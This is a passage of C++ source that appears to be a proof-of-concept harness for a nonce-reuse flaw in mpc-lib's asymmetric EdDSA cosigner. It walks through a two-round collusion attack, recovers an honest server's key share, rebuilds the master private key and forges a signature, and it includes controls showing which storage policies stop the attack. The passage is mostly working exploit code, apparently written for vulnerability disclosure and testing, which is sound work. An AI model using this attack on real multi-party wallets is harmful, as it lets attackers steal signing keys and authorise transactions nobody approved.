    byte_vector_t t(n);
    BN_bn2binpad(b, t.data(), (int)n);
    return t;
}
static std::string bn_hex(const BIGNUM* b)
{
    char* h = BN_bn2hex(b);
    std::string s = h ? h : "";
    OPENSSL_free(h);
    return s;
}

struct field_t
{
    bn_ptr L;
    field_t() : L(bn_alloc())
    {
        BIGNUM* l = nullptr;
        BN_hex2bn(&l, ED25519_L_HEX);
        L.reset(l);
    }
    bn_ptr add(const BIGNUM* a, const BIGNUM* b) const
    {
        BN_CTX* c = BN_CTX_new();
        bn_ptr r = bn_alloc();
        BN_mod_add(r.get(), a, b, L.get(), c);
        BN_CTX_free(c);
        return r;
    }
    bn_ptr sub(const BIGNUM* a, const BIGNUM* b) const
    {
        BN_CTX* c = BN_CTX_new();
        bn_ptr r = bn_alloc();
        BN_mod_sub(r.get(), a, b, L.get(), c);
        BN_CTX_free(c);
        return r;
    }
    bn_ptr mul(const BIGNUM* a, const BIGNUM* b) const
    {
        BN_CTX* c = BN_CTX_new();
        bn_ptr r = bn_alloc();
        BN_mod_mul(r.get(), a, b, L.get(), c);
        BN_CTX_free(c);
        return r;
    }
    bn_ptr inv(const BIGNUM* a) const
    {
        BN_CTX* c = BN_CTX_new();
        bn_ptr r(BN_mod_inverse(nullptr, a, L.get(), c), BN_free);
        BN_CTX_free(c);
        return r;
    }
};

static const field_t F;

// The attacker's BIP-32 tweak for the path (0 for the empty path).
static bn_ptr derive_tweak(const elliptic_curve256_algebra_ctx_t* ctx, const fbc::cmp_key_metadata& meta, const signing_context& c, PubKey derived_pub)
{
    static const PrivKey ZERO = {0};
    HDChaincode cc;
    memcpy(cc, c.chaincode.data(), sizeof(cc));
    if (c.path.empty())
    {
        memset(derived_pub, 0, sizeof(PubKey));
        memcpy(derived_pub, meta.public_key, sizeof(ed25519_point_t));
        return bn_alloc();
    }
    PrivKey tweak = {0};
    if (derive_private_and_public_keys(ctx, tweak, derived_pub, meta.public_key, ZERO, cc, c.path.data(), (uint32_t)c.path.size()) != HD_DERIVE_SUCCESS)
        abort();
    return bn_be(tweak, sizeof(tweak));
}

// What derivation_key_delta() gives each of the n signers: tweak / n.
static bn_ptr split_delta(const BIGNUM* tweak, size_t n)
{
    uint8_t n_be[32] = {0};
    n_be[sizeof(n_be) - 1] = (uint8_t)n;
    return F.mul(tweak, F.inv(bn_be(n_be, sizeof(n_be)).get()).get());
}

// ----------------------------------------------------------------- the attack
// What happens between the two broadcast_si calls.
enum class refill_mode
{
    none,             // nothing: the client has no nonce left to sign round 2 with
    client_only,      // the client refreshes its OWN nonce, but no batch reaches the honest server
    client_and_honest // the ordinary second batch reaches the honest server
};

struct attack_outcome
{
    call_result batch1, session_start, client1, colluding1, server1, client_batch2, server_batch2, client2, server2;
    std::vector<eddsa_signature> partial1, partial2, out1, out2;
    std::set<uint64_t> send_to1, send_to2;
    bool final1 = false, final2 = false;
    elliptic_curve_scalar k_after_call1{};
    bool have_k1 = false;
    bool others_ok = true; // every other server also completed its round-1 broadcast_si
    // The attacker's arithmetic over what it saw.
    bn_ptr x_recovered = bn_alloc(); // from the two s values the honest server sent
    bn_ptr x_wrong = bn_alloc();      // the same equations under the opposite assumption about which server adds the client's s
    bn_ptr x_from_nonce = bn_alloc(); // from ONE s and the nonce the library kept
    bool r_differs = false, hram_differs = false;
    std::string witness_r1, witness_r2, witness_hram1, witness_hram2;
    bool honest_is_min = false;
};

static attack_outcome run_attack(world& w, size_t honest_idx, const signing_context& c, const std::string& txid, refill_mode refill)
{
    attack_outcome a;
    const std::vector<party*> servers = w.servers();
    party& honest = *servers[honest_idx];
    party& colluding = colluding_of(servers, honest_idx);
    const uint64_t index = 0;
    const auto ids = signer_ids(servers);

    // ---- round 1: an ordinary session up to the servers' s
    a.batch1 = batch(*w.client, servers, c.key_id, txid + "-batch-1", index);
    if (!a.batch1.ok)
        return a;
    session s;
    a.session_start = start_session(servers, c, txid, index, s);
    if (!a.session_start.ok)
        return a;
    a.client1 = client_sign(*w.client, servers, c, txid, index, s.server_Rs, a.partial1);
    if (!a.client1.ok)
        return a;
    for (size_t i = 0; i < servers.size(); ++i)
    {
        if (servers[i] == &honest)
            continue;
        std::vector<eddsa_signature> out;
        std::set<uint64_t> to;
        bool final = false;
        const call_result r = server_broadcast_si(*servers[i], txid, a.partial1, out, to, final); // the others behave normally in round 1
        if (servers[i] == &colluding)
            a.colluding1 = r;
        else
            a.others_ok = a.others_ok && r.ok;
    }
    a.server1 = server_broadcast_si(honest, txid, a.partial1, a.out1, a.send_to1, a.final1);
    a.have_k1 = honest.spool.persisted_nonce(txid, a.k_after_call1);
    if (!a.server1.ok)
        return a;

    // ---- between the rounds: an ordinary preprocessing batch. Slot 0 was
    // consumed by broadcast_si, so a replenishable store takes it. Only the
    // honest server is involved: the colluding server takes no part in round 2.
    if (refill != refill_mode::none)
    {
        std::vector<eddsa_commitment> commitments;
        a.client_batch2 = client_preprocess(*w.client, ids, c.key_id, txid + "-batch-2", index, commitments);
        if (a.client_batch2.ok && refill == refill_mode::client_and_honest)
            a.server_batch2 = deliver_batch(honest, ids, c.key_id, txid + "-batch-2", index, commitments);
    }

    // ---- round 2: same txid, same message, fresh client nonce, but the client
    // is handed round 1's R as "the servers' R". The honest server sees no
    // message from the client in this round: it reads its own stored state.
    std::map<uint64_t, std::vector<elliptic_curve_point>> round2_Rs;
    for (const auto& p : servers)
    {
        elliptic_curve_point q{};
        memcpy(q.data, a.out1[0].R, sizeof(ed25519_point_t));
        round2_Rs[p->id].push_back(q);
    }
    a.client2 = client_sign(*w.client, servers, c, txid, index, round2_Rs, a.partial2);
    a.server2 = server_broadcast_si(honest, txid, a.partial2, a.out2, a.send_to2, a.final2);
    if (!a.server2.ok)
        return a;

    // ---- the attacker's arithmetic, from what the two servers received
    const auto alg = std::unique_ptr<elliptic_curve256_algebra_ctx_t, void (*)(elliptic_curve256_algebra_ctx_t*)>(
        elliptic_curve256_new_ed25519_algebra(), elliptic_curve256_algebra_ctx_free);
    const ed25519_algebra_ctx_t* ed = (const ed25519_algebra_ctx_t*)alg->ctx;
    const fbc::cmp_key_metadata meta = colluding.keys.oracle_metadata(c.key_id);
    PubKey derived_pub = {0};
    const bn_ptr delta = split_delta(derive_tweak(alg.get(), meta, c, derived_pub).get(), servers.size() + 1);
    ed25519_le_scalar_t h1{}, h2{};
    if (ed25519_calc_hram(ed, &h1, &a.out1[0].R, (const ed25519_point_t*)derived_pub, c.message.data(), (uint32_t)c.message.size(), c.keccak ? 1 : 0) != ELLIPTIC_CURVE_ALGEBRA_SUCCESS)
        abort();
    if (ed25519_calc_hram(ed, &h2, &a.out2[0].R, (const ed25519_point_t*)derived_pub, c.message.data(), (uint32_t)c.message.size(), c.keccak ? 1 : 0) != ELLIPTIC_CURVE_ALGEBRA_SUCCESS)
        abort();
    const bn_ptr hram1 = bn_le(h1, sizeof(h1)); // the hash, read as a little-endian scalar
    const bn_ptr hram2 = bn_le(h2, sizeof(h2));

    a.r_differs = memcmp(a.out1[0].R, a.out2[0].R, sizeof(ed25519_point_t)) != 0;
    a.hram_differs = BN_cmp(hram1.get(), hram2.get()) != 0;
    a.witness_r1 = hex(a.out1[0].R, 32);
    a.witness_r2 = hex(a.out2[0].R, 32);
    a.witness_hram1 = hex(h1, 32);
    a.witness_hram2 = hex(h2, 32);
    // Mirrors asymmetric_eddsa_cosigner_server.cpp:356 (min_signer_id = *send_to.begin()): only that
    // server adds the client's s to its own at L414. send_to1 is the library's own output for call 1.
    a.honest_is_min = !a.send_to1.empty() && honest.id == *a.send_to1.begin();

    for (const bool strip : {true, false})
    {
        bn_ptr s1 = bn_be(a.out1[0].s, 32);
        bn_ptr s2 = bn_be(a.out2[0].s, 32);
        if (strip)
        {
            s1 = F.sub(s1.get(), bn_be(a.partial1[0].s, 32).get());
            s2 = F.sub(s2.get(), bn_be(a.partial2[0].s, 32).get());
        }
        // s_i = hram_i * (x + delta) + k   ->   x + delta = (s1 - s2) / (hram1 - hram2)
        bn_ptr x = F.sub(F.mul(F.sub(s1.get(), s2.get()).get(), F.inv(F.sub(hram1.get(), hram2.get()).get()).get()).get(), delta.get());
        (strip == a.honest_is_min) ? a.x_recovered = std::move(x) : a.x_wrong = std::move(x);
    }
    {
        // x + delta = (s1 - k) / hram1, using the nonce the library still holds after call 1
        bn_ptr s1 = bn_be(a.out1[0].s, 32);
        if (a.honest_is_min)
            s1 = F.sub(s1.get(), bn_be(a.partial1[0].s, 32).get());
        a.x_from_nonce = F.sub(F.mul(F.sub(s1.get(), bn_le(a.k_after_call1.data, 32).get()).get(), F.inv(hram1.get()).get()).get(), delta.get());
    }
    return a;
}

// ----------------------------------------------------------------- experiments
static signing_context make_context(const world& w, bool keccak, const std::vector<uint32_t>& path)
{
    signing_context c;
    c.key_id = w.key_id;
    c.chaincode.resize(32);
    RAND_bytes(c.chaincode.data(), 32);
    c.path = path;
    const std::string m = "F-16: the message the client asked to sign";
    c.message.assign(m.begin(), m.begin() + 32);
    c.keccak = keccak;
    for (party* p : w.everyone())
        p->plat.keccak = keccak;
    return c;
}

struct normal_outcome
{
    call_result session_start, client;
    std::vector<call_result> si; // per server
    std::vector<bool> final;
    std::vector<call_result> get; // per server
    replay_results replay;
    bool verified = false;
};

// A normal 3-party session, the way eddsa_sign() in eddsa_offline_test.cpp runs
// it. With `with_replays`, every call is followed by its immediate repeat, as
// the bundled test does, and the outcome of each repeat is recorded.
static normal_outcome normal_session(world& w, const signing_context& c, const std::string& txid, bool new_batch, bool with_replays = false)
{
    normal_outcome n;
    const std::vector<party*> servers = w.servers();
    const uint64_t index = 0;
    if (new_batch && !batch(*w.client, servers, c.key_id, txid + "-batch", index).ok)
        return n;
    session s;
    n.session_start = start_session(servers, c, txid, index, s, with_replays ? &n.replay : nullptr);
    if (!n.session_start.ok)
        return n;
    std::vector<eddsa_signature> partial;
    n.client = client_sign(*w.client, servers, c, txid, index, s.server_Rs, partial);
    if (!n.client.ok)
        return n;
    if (with_replays)
    {
        std::vector<eddsa_signature> again;
        n.replay.client_sign = client_sign(*w.client, servers, c, txid, index, s.server_Rs, again); // L354
    }
    std::map<uint64_t, std::vector<eddsa_signature>> sigs;
    n.si.resize(servers.size());
    n.final.resize(servers.size());
    for (size_t i = 0; i < servers.size(); ++i)
    {
        std::set<uint64_t> send_to;
        bool final = false;
        n.si[i] = server_broadcast_si(*servers[i], txid, partial, sigs[servers[i]->id], send_to, final);
        n.final[i] = final;
        if (!n.si[i].ok)
            return n;
        if (with_replays)
        {
            std::vector<eddsa_signature> again;
            std::set<uint64_t> again_to;
            bool again_final = false;
            n.replay.broadcast_si.push_back(server_broadcast_si(*servers[i], txid, partial, again, again_to, again_final)); // L368
        }
    }
    const auto alg = std::unique_ptr<elliptic_curve256_algebra_ctx_t, void (*)(elliptic_curve256_algebra_ctx_t*)>(
        elliptic_curve256_new_ed25519_algebra(), elliptic_curve256_algebra_ctx_free);
    const ed25519_algebra_ctx_t* ed = (const ed25519_algebra_ctx_t*)alg->ctx;
    const fbc::cmp_key_metadata meta = servers[0]->keys.oracle_metadata(c.key_id);
    PubKey derived_pub = {0};
    derive_tweak(alg.get(), meta, c, derived_pub);
    n.get.resize(servers.size());
    n.verified = true;
    for (size_t i = 0; i < servers.size(); ++i)
    {
        std::vector<eddsa_signature> final_sigs;
        n.get[i] = invoke([&] { servers[i]->server.get_eddsa_signature(txid, sigs, final_sigs); });
        if (!n.get[i].ok || final_sigs.size() != 1)
        {
            n.verified = false;
            return n;
        }
        if (with_replays)
        {
            std::vector<eddsa_signature> again;
            n.replay.get_signature.push_back(invoke([&] { servers[i]->server.get_eddsa_signature(txid, sigs, again); })); // L390
        }
        uint8_t raw[64];
        memcpy(raw, final_sigs[0].R, 32);
        memcpy(raw + 32, final_sigs[0].s, 32);
        n.verified = n.verified && verify(ed, derived_pub, c.message.data(), c.message.size(), raw, c.keccak);
    }
    return n;
}

// Every repeat threw, and with that specific code.
static bool all_threw(const std::vector<call_result>& v, cosigner_exception::exception_code code)
{
    if (v.empty())
        return false;
    for (const auto& r : v)
        if (r.ok || r.code != code)
            return false;
    return true;
}

static std::string describe_all(const std::vector<call_result>& v)
{
    std::string s;
    for (size_t i = 0; i < v.size(); ++i)
        s += (i ? ", " : "") + std::string("server ") + std::to_string(SERVER_A + i) + " " + describe(v[i]);
    return s.empty() ? std::string("not reached") : s;
}

static bool all_ok(const std::vector<call_result>& v)
{
    for (const auto& r : v)
        if (!r.ok)
            return false;
    return true;
}

static int g_attack_number = 0;
static int g_attacks_reproduced = 0; // attack sessions that recovered a share with 0 aborts

// The whole key as the attacker can compute it: the share(s) it recovered plus
// every share it owns (its client device and the server it runs).
static bn_ptr assemble_master_key(const world& w, const std::string& key_id, const std::vector<party*>& owned, const std::vector<const BIGNUM*>& recovered)
{
    bn_ptr x = bn_alloc();
    elliptic_curve_scalar share{};
    w.client->keys.oracle_share(key_id, share);
    x = F.add(x.get(), bn_be(share.data, 32).get());
    for (const party* p : owned)
    {
        p->keys.oracle_share(key_id, share);
        x = F.add(x.get(), bn_be(share.data, 32).get());
    }
    for (const BIGNUM* r : recovered)
        x = F.add(x.get(), r);
    return x;
}

// Two claims about a scalar x that should be the master private key: x * B is
// the master public key, and a signature made from x verifies.
static std::string check_master_key(const world& w, const signing_context& c, const BIGNUM* x, const char* what)
{
    const auto alg = std::unique_ptr<elliptic_curve256_algebra_ctx_t, void (*)(elliptic_curve256_algebra_ctx_t*)>(
        elliptic_curve256_new_ed25519_algebra(), elliptic_curve256_algebra_ctx_free);
    const ed25519_algebra_ctx_t* ed = (const ed25519_algebra_ctx_t*)alg->ctx;
    const fbc::cmp_key_metadata meta = w.client->keys.oracle_metadata(c.key_id);
    elliptic_curve_point full_pub{};
    const byte_vector_t x_be = be_bytes(x, 32);
    if (alg->generator_mul(alg.get(), &full_pub.data, (const elliptic_curve256_scalar_t*)x_be.data()) != ELLIPTIC_CURVE_ALGEBRA_SUCCESS)
        abort();
    const std::string key_label = std::string(what) + " = the master private key (x * B == master public key)";
    CHECK(key_label.c_str(), memcmp(full_pub.data, meta.public_key, sizeof(ed25519_point_t)) == 0);

    PubKey derived_pub = {0};
    const bn_ptr tweak = derive_tweak(alg.get(), meta, c, derived_pub);
    const byte_vector_t x_derived = be_bytes(F.add(x, tweak.get()).get(), 32);
    const std::string forged_msg = "authorised by nobody: forged with the key recovered from the honest server";
    uint8_t sig[64];
    if (ed25519_algebra_sign(ed, (const ed25519_scalar_t*)x_derived.data(), (const uint8_t*)forged_msg.data(), (uint32_t)forged_msg.size(), c.keccak ? 1 : 0, sig) != ELLIPTIC_CURVE_ALGEBRA_SUCCESS)
        abort();
    const bool forgery_ok = verify(ed, derived_pub, (const uint8_t*)forged_msg.data(), forged_msg.size(), sig, c.keccak);
    CHECKD(c.path.empty() ? "forged signature under the MASTER key verifies" : "forged signature under the derived key verifies",
        forgery_ok, "%s, message \"%s\"", c.keccak ? "mpc-lib ed25519_verify (Keccak)" : "OpenSSL EVP_DigestVerify (SHA-512)", forged_msg.data());
    return hex(sig, 64);
}

static void attack_config(world& w, size_t honest_idx, bool keccak, const std::vector<uint32_t>& path, const char* title, bool witness)
{
    header(title);
    const signing_context c = make_context(w, keccak, path);
    const std::string txid = "f16-attack-" + std::to_string(g_attack_number++);
    party& honest = *w.servers()[honest_idx];
    party& colluding = colluding_of(w.servers(), honest_idx);
    const auto t0 = std::chrono::steady_clock::now();
    const attack_outcome a = run_attack(w, honest_idx, c, txid, refill_mode::client_and_honest);
    const double msec = msec_since(t0);

    CHECKD("round 1: batch, offline, decommit, broadcast_r, client s, honest broadcast_si all accepted",
        a.batch1.ok && a.session_start.ok && a.client1.ok && a.colluding1.ok && a.others_ok && a.server1.ok,
        "batch %s, session %s, client %s, colluding %s, honest %s",
        describe(a.batch1).c_str(), describe(a.session_start).c_str(), describe(a.client1).c_str(), describe(a.colluding1).c_str(), describe(a.server1).c_str());
    if (!a.server1.ok)
        return;
    CHECKD("n > 2: the session stays open after broadcast_si (final_signature == false)", !a.final1, "n = %zu, final = %d", w.servers().size() + 1, (int)a.final1);
    CHECK("round 1: the honest server's s is addressed to the colluding server too (send_to)", a.send_to1.count(colluding.id) == 1);
    CHECKD("C: after broadcast_si the spent nonce is still in the data the library handed to store_signing_data",
        a.have_k1 && !all_zero(a.k_after_call1.data, 32), "k (little endian) = %s", hex(a.k_after_call1.data, 32).c_str());
    CHECKD("between the rounds: an ordinary second preprocessing batch lands in the consumed slot",
        a.client_batch2.ok && a.server_batch2.ok, "client %s, honest %s", describe(a.client_batch2).c_str(), describe(a.server_batch2).c_str());
    CHECKD("round 2: client signs the same request with a fresh nonce, honest broadcast_si accepted on the SAME txid",
        a.client2.ok && a.server2.ok, "client %s, honest %s, %zu exception(s) on the honest server, %zu ERROR-level log line(s)",
        describe(a.client2).c_str(), describe(a.server2).c_str(), (size_t)(!a.server2.ok), a.server2.lib_error_lines);
    if (!a.server2.ok)
        return;
    CHECK("round 2: still not final (no complete signature exists for this txid)", !a.final2);
    CHECK("the two calls used one nonce with two different R (hram1 != hram2)", a.r_differs && a.hram_differs);

    elliptic_curve_scalar oracle{};
    honest.keys.oracle_share(c.key_id, oracle);
    const bn_ptr x_oracle = bn_be(oracle.data, 32);
    const bool got_it = BN_cmp(a.x_recovered.get(), x_oracle.get()) == 0;
    CHECKD("x_honest = (s1 - s2) / (hram1 - hram2) - delta  equals the honest server's stored long-term share",
        got_it, "recovered %s..., stored %s...", bn_hex(a.x_recovered.get()).substr(0, 16).c_str(), bn_hex(x_oracle.get()).substr(0, 16).c_str());
    CHECK("control: the same equations under the opposite min-id assumption give a different scalar", BN_cmp(a.x_wrong.get(), x_oracle.get()) != 0);
    CHECK("C: with the nonce the library kept, ONE call already gives the share: x = (s1 - k) / hram1 - delta",
        a.have_k1 && BN_cmp(a.x_from_nonce.get(), x_oracle.get()) == 0);
    if (!got_it)
        return;

    const bn_ptr x_master = assemble_master_key(w, c.key_id, {&colluding}, {a.x_recovered.get()});
    const std::string sig_hex = check_master_key(w, c, x_master.get(), "recovered share + the 2 shares the attacker own");

    CHECK("the honest store never served one commitment twice (single-use honored throughout)", honest.spool.values_served_twice == 0);
    CHECKD("whole attack: 2 broadcast_si calls, 0 exceptions on the honest server, 0 ERROR-level log lines",
        a.server1.lib_error_lines == 0 && a.server2.lib_error_lines == 0, "%.0f ms", msec);

    if (witness)
    {
        printf("    witness\n");
        printf("        txid                       %s\n", txid.c_str());
        printf("        R1                         %s\n", a.witness_r1.c_str());
        printf("        R2                         %s\n", a.witness_r2.c_str());
        printf("        hram1 (little endian)      %s\n", a.witness_hram1.c_str());
        printf("        hram2 (little endian)      %s\n", a.witness_hram2.c_str());
        printf("        s1 as sent by honest id %2llu  %s%s\n", (unsigned long long)honest.id, hex(a.out1[0].s, 32).c_str(),
            a.honest_is_min ? "  (includes the client's s)" : "  (raw)");
        printf("        s2 as sent by honest id %2llu  %s\n", (unsigned long long)honest.id, hex(a.out2[0].s, 32).c_str());
        printf("        x_honest                  %s\n", bn_hex(a.x_recovered.get()).c_str());
        printf("        master x                  %s\n", bn_hex(x_master.get()).c_str());
        printf("        forged signature          %s\n", sig_hex.c_str());
    }
    ++g_attacks_reproduced;
}

// n = 4. The attacker is the client plus ONE server, so it owns 2 of the 4
// shares. Each other server falls to its own two-call session; the master key
// needs both of them.
static void attack_n4()
{
    const std::vector<uint32_t> path{44, 501, 0, 0, 0};
    header("B6 n = 4: attacker = client + server 11; honest servers 12 and 13, one session each, SHA-512");
    const auto t0 = std::chrono::steady_clock::now();
    world w = make_world("f16-ed25519-4-of-4", 3, pool_policy::replenishable);
    CHECKD("B6 fresh 4-party key {client, servers 11, 12, 13} generated by the stock CMP keygen", w.keygen_ok, "%.0f ms", msec_since(t0));
    if (!w.keygen_ok)
        return;
    const std::vector<party*> servers = w.servers();
    std::vector<bn_ptr> recovered;
    bool all = true;
    for (const size_t honest_idx : {servers.size() - 2, servers.size() - 1})
    {
        party& honest = *servers[honest_idx];
        const signing_context c = make_context(w, false, path);
        const attack_outcome a = run_attack(w, honest_idx, c, "f16-attack-n4-" + std::to_string(honest.id), refill_mode::client_and_honest);
        elliptic_curve_scalar oracle{};
        honest.keys.oracle_share(c.key_id, oracle);
        const bn_ptr x_oracle = bn_be(oracle.data, 32);
        const bool got_it = BN_cmp(a.x_recovered.get(), x_oracle.get()) == 0;
        const std::string label = "honest server " + std::to_string(honest.id) + ": second batch accepted, second broadcast_si accepted on the same txid, share recovered, 0 aborts";
        CHECKD(label.c_str(),
            a.server1.ok && a.server_batch2.ok && a.server2.ok && got_it && a.server1.lib_error_lines == 0 && a.server2.lib_error_lines == 0,
            "batch 2 %s, call 2 %s, recovered %s..., stored %s...", describe(a.server_batch2).c_str(), describe(a.server2).c_str(),
            bn_hex(a.x_recovered.get()).substr(0, 16).c_str(), bn_hex(x_oracle.get()).substr(0, 16).c_str());
        if (got_it && a.server2.ok)
        {
            ++g_attacks_reproduced;
            recovered.push_back(bn_alloc());
            BN_copy(recovered.back().get(), a.x_recovered.get());
        }
        else
            all = false;
    }
    if (!all)
        return;
    const signing_context c = make_context(w, false, path);
    const bn_ptr x_master = assemble_master_key(w, c.key_id, {&colluding_of(servers, servers.size() - 2)}, {recovered[0].get(), recovered[1].get()});
    check_master_key(w, c, x_master.get(), "the 2 recovered shares + the 2 shares the attacker owns");
}

static void controls(world& w3)
{
    const std::vector<uint32_t> path{44, 501, 0, 0, 0};
    header("D. Controls: the same orchestration when the store refuses the refill, one batch per key, or n = 2");
    {
        // D1: the repo's own eddsa_offline_test.cpp mock
        world w = make_world("f16-control-create-once", 2, pool_policy::create_once);
        CHECK("D1 fresh 3-party key for a CREATE_ONCE store", w.keygen_ok);
        const attack_outcome a = run_attack(w, 0, make_context(w, false, path), "f16-d1", refill_mode::client_and_honest);
        CHECKD("D1 CREATE_ONCE: second batch refused (create_preprocessed_data throws for an existing key)",
            a.server1.ok && a.client_batch2.ok && !a.server_batch2.ok && a.server_batch2.code == cosigner_exception::INVALID_TRANSACTION, "%s", describe(a.server_batch2).c_str());
        CHECKD("D1 CREATE_ONCE: the client can still sign round 2, but the honest server's consumed slot refuses it",
            a.client2.ok && !a.server2.ok && a.server2.code == cosigner_exception::INVALID_PRESIGNING_INDEX, "client %s, honest %s", describe(a.client2).c_str(), describe(a.server2).c_str());
        CHECKD("D1 the spent nonce is STILL in what the library hands to store_signing_data after broadcast_si: this part does not depend on the store",
            a.have_k1 && !all_zero(a.k_after_call1.data, 32), "k (little endian) = %s", hex(a.k_after_call1.data, 32).c_str());
    }
    {
        world w = make_world("f16-control-single-use-index", 2, pool_policy::single_use_index);
        CHECK("D2 fresh 3-party key for a SINGLE_USE_INDEX store", w.keygen_ok);
        const attack_outcome a = run_attack(w, 0, make_context(w, false, path), "f16-d2", refill_mode::client_and_honest);
        CHECKD("D2 SINGLE_USE_INDEX: second batch refused (the index was already written)",
            a.server1.ok && a.client_batch2.ok && !a.server_batch2.ok && a.server_batch2.code == cosigner_exception::INVALID_PRESIGNING_INDEX, "%s", describe(a.server_batch2).c_str());
        CHECKD("D2 SINGLE_USE_INDEX: the client can still sign round 2, but the honest server's consumed slot refuses it",
            a.client2.ok && !a.server2.ok && a.server2.code == cosigner_exception::INVALID_PRESIGNING_INDEX, "client %s, honest %s", describe(a.client2).c_str(), describe(a.server2).c_str());
        CHECKD("D2 the spent nonce is still handed to store_signing_data here as well",
            a.have_k1 && !all_zero(a.k_after_call1.data, 32), "k (little endian) = %s", hex(a.k_after_call1.data, 32).c_str());
    }
    {
        // The store would take a new batch, but none is delivered: the single-use
        // slot at L366 is the check that stops the attack.
        const attack_outcome a = run_attack(w3, 0, make_context(w3, false, path), "f16-d3", refill_mode::client_only);
        CHECKD("D3 REPLENISHABLE, the client refreshes its own nonce but NO batch reaches the honest server: consumed slot refuses the second broadcast_si",
            a.server1.ok && a.client2.ok && !a.server2.ok && a.server2.code == cosigner_exception::INVALID_PRESIGNING_INDEX, "client %s, honest %s", describe(a.client2).c_str(), describe(a.server2).c_str());
    }
    {
        const attack_outcome a = run_attack(w3, 0, make_context(w3, false, path), "f16-d3b", refill_mode::none);
        CHECKD("D3 REPLENISHABLE, nothing between the calls: the client has no nonce left for round 2, so nothing is sent",
            a.server1.ok && !a.client2.ok && a.client2.code == cosigner_exception::INVALID_PRESIGNING_INDEX, "client %s", describe(a.client2).c_str());
    }
    {
        // D5: what CREATE_ONCE blocks is a SECOND batch, not start_index > 0
        world w = make_world("f16-control-create-once-batches", 2, pool_policy::create_once);
        CHECK("D5 fresh 3-party key for a CREATE_ONCE store", w.keygen_ok);
        if (w.keygen_ok)
        {
            const std::vector<party*> servers = w.servers();
            const auto ids = signer_ids(servers);
            std::vector<eddsa_commitment> commitments;
            const call_result c2 = client_preprocess(*w.client, ids, w.key_id, "f16-d5-a", 2, commitments);
            const call_result first = c2.ok ? deliver_batch(*servers[0], ids, w.key_id, "f16-d5-a", 2, commitments) : call_result();
            const call_result c3 = first.ok ? client_preprocess(*w.client, ids, w.key_id, "f16-d5-b", 3, commitments) : call_result();
            const call_result second = c3.ok ? deliver_batch(*servers[0], ids, w.key_id, "f16-d5-b", 3, commitments) : call_result();
            CHECKD("D5 CREATE_ONCE: a FIRST batch at start_index 2 is accepted (start_index > 0 is not what it blocks)", first.ok, "%s", describe(first).c_str());
            CHECKD("D5 CREATE_ONCE: a SECOND batch is refused even at a never-used index (3): one batch per key for the life of the pool",
                first.ok && c3.ok && !second.ok && second.code == cosigner_exception::INVALID_TRANSACTION, "%s", describe(second).c_str());
        }
    }
    {
        // D4: with one server the first call completes the signature and deletes the session
        world w = make_world("f16-ed25519-2-of-2", 1, pool_policy::replenishable);
        CHECK("D4 fresh 2-party key {client, server 11} with a REPLENISHABLE store", w.keygen_ok);
        const std::vector<party*> servers = w.servers();
        const signing_context c = make_context(w, false, path);
        const uint64_t index = 0;
        bool ok = batch(*w.client, servers, c.key_id, "f16-d4-batch", index).ok;
        session s;
        ok = ok && start_session(servers, c, "f16-d4", index, s).ok;
        std::vector<eddsa_signature> partial;
        ok = ok && client_sign(*w.client, servers, c, "f16-d4", index, s.server_Rs, partial).ok;
        std::vector<eddsa_signature> sigs1, sigs2;
        std::set<uint64_t> to1, to2;
        bool final1 = false, final2 = false;
        call_result r1, r2;
        if (ok)
        {
            r1 = server_broadcast_si(*servers[0], "f16-d4", partial, sigs1, to1, final1);
            r2 = server_broadcast_si(*servers[0], "f16-d4", partial, sigs2, to2, final2);
        }
        const auto alg = std::unique_ptr<elliptic_curve256_algebra_ctx_t, void (*)(elliptic_curve256_algebra_ctx_t*)>(
            elliptic_curve256_new_ed25519_algebra(), elliptic_curve256_algebra_ctx_free);
        const fbc::cmp_key_metadata meta = servers[0]->keys.oracle_metadata(c.key_id);
        PubKey derived_pub = {0};
        derive_tweak(alg.get(), meta, c, derived_pub);
        uint8_t raw[64] = {0};
        if (r1.ok)
        {
            memcpy(raw, sigs1[0].R, 32);
            memcpy(raw + 32, sigs1[0].s, 32);
        }
        CHECKD("D4 n = 2: first broadcast_si is final and its signature verifies (OpenSSL)",
            ok && r1.ok && final1 && openssl_ed25519_verify(derived_pub, c.message.data(), c.message.size(), raw), "%s, final = %d", describe(r1).c_str(), (int)final1);
        CHECKD("D4 n = 2: second broadcast_si on the same txid refused (the session was deleted on completion)",
            ok && r1.ok && !r2.ok && r2.code == cosigner_exception::INVALID_TRANSACTION, "%s", describe(r2).c_str());
        elliptic_curve_scalar k{};
        CHECKD("D4 n = 2: no nonce left in the store after the final call", !servers[0]->spool.persisted_nonce("f16-d4", k), "signing data removed");
    }
}

int main(int argc, char** argv)
{
    setvbuf(stdout, nullptr, _IOLBF, 0);
    for (int i = 1; i < argc; ++i)
        if (!strcmp(argv[i], "-v"))
            g_verbose = true;
    cosigner_log_init(lib_log_cb, nullptr);

    printf("F-16 PoC -- ephemeral nonce reuse in asymmetric_eddsa_cosigner_server::broadcast_si (n >= 3)\n");
    printf("  mpc-lib 00ae08b7f1bdbb887aedece384aca2f942aae432, unmodified; OpenSSL %s\n", OpenSSL_version(OPENSSL_VERSION));
    printf("  client %llu (attacker); servers %llu and %llu for n = 3 (one honest, one colluding), %llu more for n = 4\n",
        (unsigned long long)CLIENT_ID, (unsigned long long)SERVER_A, (unsigned long long)SERVER_B, (unsigned long long)(SERVER_B + 1));

    header("0. Key (stock cmp_setup_service, EDDSA_ED25519)");
    const auto t0 = std::chrono::steady_clock::now();
    world w3 = make_world("f16-ed25519-3-of-3", 2, pool_policy::replenishable);
    CHECKD("3-party key {client, server 11, server 12} generated by the stock CMP keygen", w3.keygen_ok, "%.0f ms", msec_since(t0));

    // ------------------------------------------------------------ A
    header("A. The REPLENISHABLE store as an ordinary presigning pool (all parties honest)");
    {
        const std::vector<party*> servers = w3.servers();
        const auto ids = signer_ids(servers);
        const signing_context c = make_context(w3, false, {44, 501, 0, 0, 0});
        CHECKD("A1 first preprocessing batch lands in a fresh pool", batch(*w3.client, servers, c.key_id, "f16-a1", 0).ok, "2 of 2 servers accepted");
        const normal_outcome n2 = normal_session(w3, c, "f16-a2", false, true); // with every replay attempt of the bundled test
        CHECKD("A2 normal 3-party session on slot 0: both servers' final signature verifies (OpenSSL)",
            n2.session_start.ok && n2.client.ok && all_ok(n2.si) && all_ok(n2.get) && n2.verified, "verified = %d", (int)n2.verified);

        // A7: every REQUIRE_THROWS_AS replay assertion of eddsa_sign(), with the REPLENISHABLE store.
        // None of these is stopped by the library itself: each one is the store refusing.
        const replay_results& rp = n2.replay;
        const bool ran = n2.verified;
